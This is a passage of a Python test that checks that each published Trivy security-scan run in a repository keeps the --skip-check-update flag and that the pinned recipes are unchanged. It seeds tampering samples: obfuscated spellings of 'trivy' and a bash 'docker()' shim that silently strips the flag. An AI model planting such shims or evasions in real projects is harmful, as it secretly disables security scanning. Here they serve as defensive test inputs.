        problems.append(("the listed runs are not each found once", sorted(set(_TRIVY_RUNS) ^ set(seen))))
    if "SECURITY.md" in texts and tuple(
            m[2] for m in _TRIVY_FENCE.findall(texts["SECURITY.md"])) != _SECURITY_MD_RECIPES:
        problems.append(("SECURITY.md's fenced recipe blocks are not the ones held here",))
    doc = texts.get("scripts/capture_scan.py")
    if doc is not None and hashlib.sha256(doc.encode("utf-8")).hexdigest() != _CAPTURE_SCAN_DOC_SHA256:
        problems.append(("scripts/capture_scan.py's docstring is not the one held here",))
    return problems


def test_each_published_trivy_run_applies_the_checks_built_into_the_pinned_image(tmp_path):
    """Trivy fetches a checks bundle by a moving tag unless told not to, so
    each run the tree publishes (CI's gate, both runs in the scan script, and
    both capture recipes) passes --skip-check-update. The test reads the files
    _trivy_texts names: shell scripts by suffix or #! line, YAML files,
    Makefiles, Dockerfiles, .toml/.cfg/.ini files, every line of every
    Markdown file and the docstring of every script. Each line in them that
    holds the word trivy, in any case, once backslashes and quotes are
    removed, must be one of the lines listed here: a run, held verbatim, whose
    own command carries the flag, or a line listed as not a run. A sweep
    result line in SAMPLE_RUN.md is the name of an entry in
    scripts/mutation_suite.py. SECURITY.md's fenced recipe blocks are held
    whole, and so is scripts/capture_scan.py's docstring, by its hash, so a
    line added to either is refused whatever it says. A run that never spells
    the word, or one in Python code, is outside this test;
    scripts/security_scan.sh and the CI workflow are pinned whole by their
    hashes in scripts/check_infra_claims.py. Each kind of edit below is
    refused."""
    root = pathlib.Path(__file__).resolve().parent.parent
    names = {m["name"] for m in _load_script("mutation_suite").MUTATIONS}
    texts = _trivy_texts(root)
    assert _trivy_problems(texts, names) == []
    sec = texts["SECURITY.md"]
    recipe = 'TRIVY=$(grep -oP'
    assert sec.count(recipe) == 1
    seeded = {
        "a backslash inside the word": sec + "\ntriv\\y config /src\n",
        "quotes inside the word": sec + "\nt'ri'\"vy\" config /src\n",
        "a continuation inside the word": sec + "\ndocker run aquasec/triv\\\ny config /src\n",
        "a run in a four-backtick fence": sec + "\n````\ndocker run aquasec/trivy config /src\n````\n",
        "a run in an unclosed fence": sec + "\n```\ndocker run aquasec/trivy config /src\n",
        "a run in an indented block": sec + "\n\n    docker run aquasec/trivy config /src\n",
        "a function added to a recipe block": sec.replace(
            recipe, 'docker() { command docker "${@/--skip-check-update/}"; }\n' + recipe, 1),
    }
    for why, text in seeded.items():
        assert _trivy_problems(dict(texts, **{"SECURITY.md": _trivy_text_of(text)}), names), why
    doc = texts["scripts/capture_scan.py"]
    assert doc.count(recipe) == 1
    shim = doc.replace(recipe, 'docker() { command docker "${@/--skip-check-update/--quiet}"; }\n    '
                       + recipe, 1)
    assert _trivy_problems(dict(texts, **{"scripts/capture_scan.py": shim}), names), "shim in capture_scan.py"
    for rel, text in (("scripts/rescan.bash", "docker run aquasec/trivy config /src\n"),
                      ("scripts/rescan", "#!/bin/sh\ndocker run aquasec/trivy config /src\n")):
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(text)
        assert [p for p in _trivy_problems(_trivy_texts(tmp_path), names)
                if p[:2] == ("a line naming trivy that is not listed", rel)], rel
        (tmp_path / rel).unlink()
    joined = doc.replace("\n\nWhy this exists.", " Why this exists.", 1)
    assert joined != doc and _trivy_problems(dict(texts, **{"scripts/capture_scan.py": joined}), names)
